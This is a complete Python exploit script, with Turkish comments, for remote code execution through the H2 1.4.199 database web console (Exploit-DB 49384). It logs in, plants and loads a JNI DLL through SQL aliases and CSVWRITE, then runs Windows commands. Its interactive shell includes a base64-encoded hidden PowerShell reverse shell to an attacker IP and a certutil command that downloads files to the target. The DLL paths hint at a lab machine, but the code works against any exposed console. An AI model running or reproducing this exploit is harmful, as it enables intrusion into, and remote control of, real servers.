#!/usr/bin/env python3
"""
h2-rce.py - H2 1.4.199 JNI RCE (EDB 49384)
Düzeltme: JS string literal'inde backslash'ler çiftleniyor (kaybolma sorunu).
"""

import argparse
import base64
import html
import re
import sys
import requests
import requests.exceptions
import json

requests.packages.urllib3.disable_warnings()

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False

DLL_PATH = r"C:\Windows\Temp\JNIScriptEngine.dll"
DLL_CANDIDATES = [
    DLL_PATH,
    r"C:\Temp\JNIScriptEngine.dll",
    r"C:\Users\Public\JNIScriptEngine.dll",
    r"C:\Users\jacko\JNIScriptEngine.dll",
    r"C:\Users\tony\JNIScriptEngine.dll",
]

PS_PATH = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


class H2Console:
    def __init__(self, base_url, db_url, user="sa", password="",
                 jsessionid=None, edb=None, debug=False):
        self.base = base_url.rstrip("/")
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({
            "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                           "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        })
        self.db_url = db_url
        self.user = user
        self.password = password
        self.jsessionid = jsessionid
        self.edb = edb
        self.debug = debug
        if jsessionid:
            self.s.cookies.set("JSESSIONID", jsessionid)

    def _url(self, path):
        return (f"{self.base}/{path}?jsessionid={self.jsessionid}"
                if self.jsessionid else f"{self.base}/{path}")

    def login(self):
        if self.jsessionid:
            ok, out, _ = self.query("SELECT 1;")
            if ok and "1" in out:
                print(f"[+] Tarayıcı oturumu aktif (SELECT 1 -> {out})")
                return True
            print("[-] jsessionid geçersiz, yeni oturum açılıyor...")
            self.jsessionid = None
            self.s.cookies.clear()

        try:
            r = self.s.get(self.base, timeout=15, allow_redirects=True)
        except requests.exceptions.RequestException as e:
            print(f"[-] Bağlantı hatası: {e}"); return False
        m = re.search(r"jsessionid=([0-9a-fA-F]+)", r.text)
        self.jsessionid = m.group(1) if m else self.s.cookies.get("JSESSIONID", "")
        if not self.jsessionid:
            print("[-] jsessionid yok"); return False
        data = {"language": "en", "setting": "Generic H2 (Embedded)",
                "name": "Generic H2 (Embedded)", "driver": "org.h2.Driver",
                "url": self.db_url, "user": self.user, "password": self.password}
        try:
            r = self.s.post(f"{self.base}/login.do?jsessionid={self.jsessionid}",
                            data=data, timeout=15)
        except requests.exceptions.RequestException as e:
            print(f"[-] Login hatası: {e}"); return False
        if '<th class="login">Login</th>' in r.text:
            print("[-] Login başarısız"); return False
        m2 = re.search(r"jsessionid=([0-9a-fA-F]+)", r.text)
        if m2:
            self.jsessionid = m2.group(1)
            self.s.cookies.set("JSESSIONID", self.jsessionid)
        print(f"[+] Login başarılı (jsessionid={self.jsessionid})")
        return True

    def query(self, sql, timeout=300):
        try:
            r = self.s.post(self._url("query.do"), data={"sql": sql},
                            timeout=timeout, allow_redirects=True)
        except requests.exceptions.ConnectionError:
            return False, "", "Bağlantı koptu"
        except requests.exceptions.RequestException as e:
            return False, "", f"İstek hatası: {e}"
        if self.debug:
            print(f"[DEBUG] {sql[:60]}... -> {r.status_code} {len(r.text)}B")
        if r.status_code == 404:
            return False, "", "HTTP 404"
        return (self._parse_bs4(r.text) if HAS_BS4 else self._parse_regex(r.text))

    def _parse_bs4(self, body):
        soup = BeautifulSoup(body, "html.parser")
        errs = soup.select("td.error, .error, pre.error")
        if errs:
            msg = " | ".join(" ".join(n.get_text(" ", strip=True).split()) for n in errs)
            if msg:
                return False, "", msg[:500]
        tds = [td.get_text("\n", strip=True) for td in soup.select("table.result td, tr td")]
        tds = [t for t in tds if t]
        if tds:
            return True, "\n".join(tds), ""
        plain = " ".join(soup.get_text(" ", strip=True).split())
        if "Update count" in plain or "alias" in plain.lower():
            return True, plain[:300], ""
        self._dump(body)
        return False, "", f"Parse edilemedi: {plain[:250]}"

    def _parse_regex(self, body):
        err = re.findall(r'<td[^>]*class=["\']?error["\']?[^>]*>(.*?)</td>', body, re.S | re.I)
        if err:
            return False, "", re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ",
                       html.unescape(err[0]))).strip()[:500]
        cells = re.findall(r"<tr[^>]*>\s*<td[^>]*>(.*?)</td>", body, re.S | re.I)
        if cells:
            cleaned = [re.sub(r"<[^>]+>", "", re.sub(r"<br\s*/?>", "\n",
                       html.unescape(c), flags=re.I)).strip() for c in cells]
            cleaned = [c for c in cleaned if c]
            if cleaned:
                return True, "\n".join(cleaned), ""
        plain = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(body))).strip()
        if "Update count" in plain or "alias" in plain.lower():
            return True, plain[:300], ""
        self._dump(body)
        return False, "", f"Parse edilemedi: {plain[:250]}"

    def _dump(self, body):
        try:
            open("query_debug.html", "w", encoding="utf-8").write(body)
            print("[*] Ham yanıt: query_debug.html")
        except OSError:
            pass

    def ensure_jni_ready(self):
        ok, out, _ = self.query("CALL JNIScriptEngine_eval('1+1');")
        if ok and out.strip() == "2":
            print("[+] Alias zaten aktif (1+1=2)"); return True

        print("[*] CREATE ALIAS IF NOT EXISTS deneniyor...")
        self.query('CREATE ALIAS IF NOT EXISTS JNIScriptEngine_eval FOR "JNIScriptEngine.eval";')
        ok, out, _ = self.query("CALL JNIScriptEngine_eval('1+1');")
        if ok and out.strip() == "2":
            print("[+] Alias kuruldu (1+1=2)"); return True

        print("[*] System.load ile diskteki DLL aranıyor...")
        self.query('CREATE ALIAS IF NOT EXISTS System_load FOR "java.lang.System.load";')
        for p in DLL_CANDIDATES:
            ok, _, err = self.query("CALL System_load('%s');" % p.replace("'", "''"))
            if ok or "already loaded" in err.lower():
                print(f"[+] DLL yüklendi: {p}")
                return self._rebuild_alias()

        print("[*] DLL diskte yok, CSVWRITE ile yazılıyor (~44KB, 300s timeout)...")
        csv = self._extract_csvwrite()
        if not csv:
            print("[-] 49384.txt'de CSVWRITE bulunamadı. --edb yolu kontrol et.")
            return False
        ok, _, err = self.query(csv, timeout=300)
        if not ok:
            print(f"[-] CSVWRITE başarısız: {err}")
            return False
        print("[+] DLL yazıldı, System.load...")
        ok, _, err = self.query("CALL System_load('%s');" % DLL_PATH.replace("'", "''"))
        if ok or "already loaded" in err.lower():
            return self._rebuild_alias()
        print(f"[-] System.load başarısız: {err}"); return False

    def _rebuild_alias(self):
        self.query("DROP ALIAS IF EXISTS JNIScriptEngine_eval;")
        self.query('CREATE ALIAS JNIScriptEngine_eval FOR "JNIScriptEngine.eval";')
        ok, out, _ = self.query("CALL JNIScriptEngine_eval('1+1');")
        if ok and out.strip() == "2":
            print("[+] JNI RCE hazır (1+1=2)"); return True
        print(f"[-] Rebuild test başarısız: {out or ''}"); return False

    def _extract_csvwrite(self):
        if not self.edb:
            return None
        try:
            txt = open(self.edb, encoding="latin-1").read()
        except FileNotFoundError:
            print(f"[-] {self.edb} yok"); return None
        m = re.search(r"SELECT CSVWRITE\(.*?\);", txt, re.S)
        if not m:
            return None
        return m.group(0).replace("C:\\Windows\\Temp\\JNIScriptEngine.dll",
                                  DLL_PATH.replace("\\", "\\\\"))


def jni_exec(h2, cmd, mode="cmd"):
    # JS string literal'i üret (\" ve \\ doğru kaçar), ardından SQL tek tırnağını çiftle
    js_str = json.dumps(cmd)  # örn: "whoami" veya "cmd.exe /c dir"
    js = (
        f"new java.util.Scanner("
        f"java.lang.Runtime.getRuntime().exec({js_str}).getInputStream())"
        f'.useDelimiter("\\\\Z").next()'
    )
    sql_js = js.replace("'", "''")
    sql = f"CALL JNIScriptEngine_eval('{sql_js}');"
    return h2.query(sql)


def shell(h2, mode, prompt="h2-shell$ "):
    print("\n[+] Shell hazır. Windows komutları: whoami, dir, ipconfig, net user, vb.")
    print("[+] Reverse shell: !revshell <kali_ip> <port>")
    print("[+] Dosya indir: !get <url> <hedef>")
    print("[+] Çıkış: exit\n")
    while True:
        try:
            cmd = input(prompt).strip()
        except (KeyboardInterrupt, EOFError):
            print("\n[+] Çıkılıyor"); break
        if cmd.lower() in ("exit", "quit"):
            break
        if not cmd:
            continue

        # Reverse shell: kısa PowerShell payload, tam PowerShell yolu
        if cmd.startswith("!revshell "):
            parts = cmd.split(" ", 2)
            if len(parts) == 3:
                ip, port = parts[1], parts[2]
                ps = (f"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});"
                      f"$s=$c.GetStream();$b=0..65535|%{{0}};"
                      f"while(($i=$s.Read($b,0,$b.Length))-ne 0){{"
                      f"$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                      f"$r=(iex $d 2>&1|Out-String);"
                      f"$s.Write([Text.Encoding]::ASCII.GetBytes($r),0,$r.Length)}}")
                b64 = base64.b64encode(ps.encode('utf-16le')).decode()
                cmd = f'{PS_PATH} -nop -w hidden -e {b64}'
            else:
                print("Kullanım: !revshell <ip> <port>"); continue

        # Dosya indirme (tırnaksız certutil)
        if cmd.startswith("!get "):
            p = cmd.split(" ", 2)
            if len(p) == 3:
                cmd = f"certutil -f -urlcache -split {p[1]} {p[2]}"
            else:
                print("Kullanım: !get <url> <hedef>"); continue

        ok, out, err = jni_exec(h2, cmd, mode)
        if ok:
            print(out if out else "(çıktı yok)")
        else:
            print(f"[-] {err}")
            if "koptu" in err:
                print("[-] Oturum düşmüş, -j ile tekrar dene"); break


def main():
    p = argparse.ArgumentParser(description="H2 1.4.199 JNI RCE (49384)")
    p.add_argument("-H", "--host", required=True)
    p.add_argument("-d", "--database-url", default="jdbc:h2:~/test")
    p.add_argument("-u", "--user", default="sa")
    p.add_argument("-p", "--password", default="")
    p.add_argument("-j", "--jsessionid", default=None)
    p.add_argument("--edb", default="/usr/share/exploitdb/exploits/java/local/49384.txt")
    p.add_argument("--ps", action="store_true")
    p.add_argument("--debug", action="store_true")
    a = p.parse_args()
    base = a.host if a.host.startswith("http") else "http://" + a.host
    h2 = H2Console(base, a.database_url, a.user, a.password, a.jsessionid, a.edb, a.debug)
    if not h2.login():
        sys.exit(1)
    if not h2.ensure_jni_ready():
        sys.exit(1)
    ok, out, err = jni_exec(h2, "whoami", "cmd")
    if not ok:
        print(f"[-] Sanity: {err}"); sys.exit(1)
    print(f"[+] Sanity OK: whoami -> {out}")
    shell(h2, "ps" if a.ps else "cmd")


if __name__ == "__main__":
    main()
